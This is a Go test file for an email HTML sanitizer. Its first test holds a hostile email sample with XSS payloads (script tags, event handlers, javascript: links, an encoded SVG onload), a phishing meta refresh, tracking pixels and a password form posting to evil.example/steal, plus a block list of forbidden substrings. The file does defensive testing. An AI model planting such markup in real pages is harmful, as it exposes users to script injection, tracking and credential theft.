package sanitize_test

import (
	"strings"
	"testing"

	"github.com/aaronl1011/letterbox/internal/mail/sanitize"
)

func TestHostileHTMLBlocked(t *testing.T) {
	hostile := `<!doctype html>
<html>
<head>
  <base href="https://evil.example/">
  <meta http-equiv="refresh" content="0;url=https://evil.example/phish">
  <style>body { background: url(https://track.example/css.gif); }</style>
  <script>alert("xss1")</script>
</head>
<body onload="alert('xss2')">
  <p style="color:#333; background-image:url(https://track.example/inline.gif)">Hello <strong>Aaron</strong></p>
  <img src="https://track.example/pixel.gif" onerror="alert('xss3')">
  <img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+">
  <svg onload="alert('xss4')"><script>alert('xss5')</script></svg>
  <iframe srcdoc="<script>top.location='https://evil.example'</script>"></iframe>
  <a href="javascript:alert('xss6')" onclick="alert('xss7')">Click</a>
  <a href="https://aaronlewis.online/docs">Safe Link</a>
  <form action="https://evil.example/steal"><input type="password" name="pw"></form>
</body>
</html>`

	res := sanitize.HTML(hostile, sanitize.Options{})

	for _, forbidden := range []string{
		"<script", "alert(", "onload", "onerror", "onclick",
		"<base", "<meta", "<style", "<svg", "<iframe", "<form", "<input",
		"javascript:", "evil.example", "track.example", "image/svg+xml",
	} {
		if strings.Contains(strings.ToLower(res.HTML), strings.ToLower(forbidden)) {
			t.Errorf("sanitized output still contains forbidden substring %q:\n%s", forbidden, res.HTML)
		}
	}

	if !strings.Contains(res.HTML, "<strong>Aaron</strong>") {
		t.Errorf("legitimate formatting lost:\n%s", res.HTML)
	}
	if !strings.Contains(res.HTML, `href="https://aaronlewis.online/docs"`) || !strings.Contains(res.HTML, `rel="noopener noreferrer nofollow"`) {
		t.Errorf("safe link not preserved with safe rel:\n%s", res.HTML)
	}
	if res.BlockedRemoteImages != 1 {
		t.Errorf("BlockedRemoteImages = %d, want 1", res.BlockedRemoteImages)
	}
}

func TestCIDAndSafeDataImages(t *testing.T) {
	in := `<p><img src="cid:logo-1" alt="Logo"><img src="data:image/png;base64,iVBORw0KGgo=" alt="Dot"></p>`
	res := sanitize.HTML(in, sanitize.Options{
		CIDResolver: func(cid string) string {
			if cid == "logo-1" {
				return "/mail/messages/m1/cid/logo-1"
			}
			return ""
		},
	})
	if !strings.Contains(res.HTML, `src="/mail/messages/m1/cid/logo-1"`) {
		t.Errorf("cid image not rewritten: %s", res.HTML)
	}
	if !strings.Contains(res.HTML, `src="data:image/png;base64,iVBORw0KGgo="`) {
		t.Errorf("safe raster data URI stripped: %s", res.HTML)
	}
}

func TestDeepNestingBudget(t *testing.T) {
	deep := strings.Repeat("<div>", 120) + "deep" + strings.Repeat("</div>", 120)
	res := sanitize.HTML(deep, sanitize.Options{})
	if !res.Truncated {
		t.Fatalf("expected Truncated=true for 120-deep nesting")
	}
}

func TestPlainTextToHTML(t *testing.T) {
	out := sanitize.PlainTextToHTML("Hi <Aaron>,\n\nCheck https://aaronlewis.online/hello\nThanks!")
	if strings.Contains(out, "<Aaron>") {
		t.Fatalf("unescaped angle brackets: %s", out)
	}
	if !strings.Contains(out, `href="https://aaronlewis.online/hello"`) {
		t.Fatalf("URL not linkified: %s", out)
	}
}
